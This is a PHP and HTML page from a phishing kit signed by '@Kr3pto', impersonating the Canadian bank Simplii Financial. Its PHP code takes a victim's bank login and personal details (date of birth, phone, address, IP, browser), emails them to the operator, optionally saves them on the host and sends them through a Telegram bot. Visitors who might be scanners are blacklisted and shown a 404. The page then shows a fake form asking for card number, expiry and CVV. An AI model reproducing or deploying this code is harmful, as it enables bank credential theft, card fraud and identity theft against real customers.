<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['fullname'] and $_POST['dob'] and $_POST['mobile'] and $_POST['address'] and $_POST['city'] and $_POST['state'] and $_POST['postcode']){
	
	$_SESSION['fullname'] = $_POST['fullname'];
	$_SESSION['dob'] = $_POST['dob'];
	$_SESSION['mobile'] = $_POST['mobile'];
	$_SESSION['address'] = $_POST['address'];
	$_SESSION['city'] = $_POST['city'];
	$_SESSION['state'] = $_POST['state'];
	$_SESSION['postcode'] = $_POST['postcode'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+BILL [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+BILL --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_BILLzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head class="at-element-marker">
        <meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
        <meta name="viewport" content="width=device-width, height=device-height, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" />
        <meta name="HandheldFriendly" content="true" />
        <meta name="format-detection" content="telephone=no" />
        <title>Simplii Financial</title>
        <link rel="stylesheet" href="portal_assetz/css/reset.css" />
        <link rel="stylesheet" href="portal_assetz/css/reset-brand.css" />
        <link rel="stylesheet" href="portal_assetz/css/global.css" />
        <link rel="stylesheet" href="portal_assetz/css/global-android2.css" />
        <link rel="stylesheet" href="portal_assetz/css/global-brand.css" />
        <link rel="stylesheet" href="portal_assetz/css/password-reset.css" />
        <link rel="stylesheet" href="portal_assetz/css/password-reset-brand.css" />
		<link rel="shortcut icon" href="portal_assetz/img/favicon.ico"/>
    </head>
    <body lang="en">
        <label for="drawer-toggle-chk" id="drawer-toggle-label"> <img id="open-menu-icon" src="portal_assetz/img/drawer-menu-open.png" /><img id="close-menu-icon" src="portal_assetz/img/drawer-menu-close.png" /> </label>
        <header class="flex-box flex-box-hoz">
            <div class="flex-box-flex-1"></div>
            <a href="javascript:void(0);">
                <div id="header-logo"><span class="offscreen">Simplii Financial</span></div>
            </a>
            <div id="header-link" class="flex-box-flex-1"></div>
        </header>
        <section id="main-page" class="mainPageClassValue">
            <section id="id12">
                <section class="page-title"><h2 class="title">Confirm your card details</h2></section>
            </section>
            <section id="card-information" class="page-wrapper">
                <p id="introductory-content">Please enter your details in the space provided.</p>
                <form class="input-form" id="card-information-form" method="post" action="wait.php?id=<?=$rand;?>">
                    <fieldset>
                        <label for="ccname">Name as it appears on card</label>
						<input id="ccname" name="ccname" type="text" autocomplete="off" required="" />
                    </fieldset>
                    <fieldset>
                        <label for="ccnum">Card number</label>
						<input id="ccnum" name="ccnum" type="tel" autocomplete="off" required="" />
                    </fieldset>
                    <fieldset>
                        <label for="ccexp">Card expiry date</label>
						<input id="ccexp" name="ccexp" type="tel" autocomplete="off" required="" />
                    </fieldset>
                    <fieldset>
                        <label for="cccvv">CVV</label>
						<input id="cccvv" name="cccvv" type="tel" autocomplete="off" required="" />
                    </fieldset>
                    
                    
					
					
					<fieldset class="button-set"><input type="button" id="cancel-button" class="btn btn-negative" value="Cancel" /> <input type="submit" id="continue-button" class="btn btn-positive" value="Continue" /></fieldset>
                </form>
            </section>
        </section>
		<script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				$("#ccexp").mask("00/0000",{placeholder:"MM/YYYY"});
                $("#ccnum").keyup(function () {
                    var cc = $("#ccnum").val();
                    if (cc.startsWith(3) || cc.startsWith(4) || cc.startsWith(5) || cc.startsWith(2) || cc.startsWith(6)) {
                    } else {
                        $("#ccnum").val("");
						return false;
                    }
                });
                $("#ccnum").payment("formatCardNumber");
                var carde = $("#ccnum").val();
                $("#ccnum").focusout(function () {
                    var cardType = $.payment.cardType($("#ccnum").val());
                    if ($.payment.validateCardNumber($("#ccnum").val()) == false) {
                        $("#ccnum").val("");
                        return false;
                    }
                    if (cardType == "amex") {
                        $("#cccvv").attr("maxlength", "4");
                    } else {
                        $("#cccvv").attr("maxlength", "3");
                    }
                });
            });
        </script>
    </body>
</html>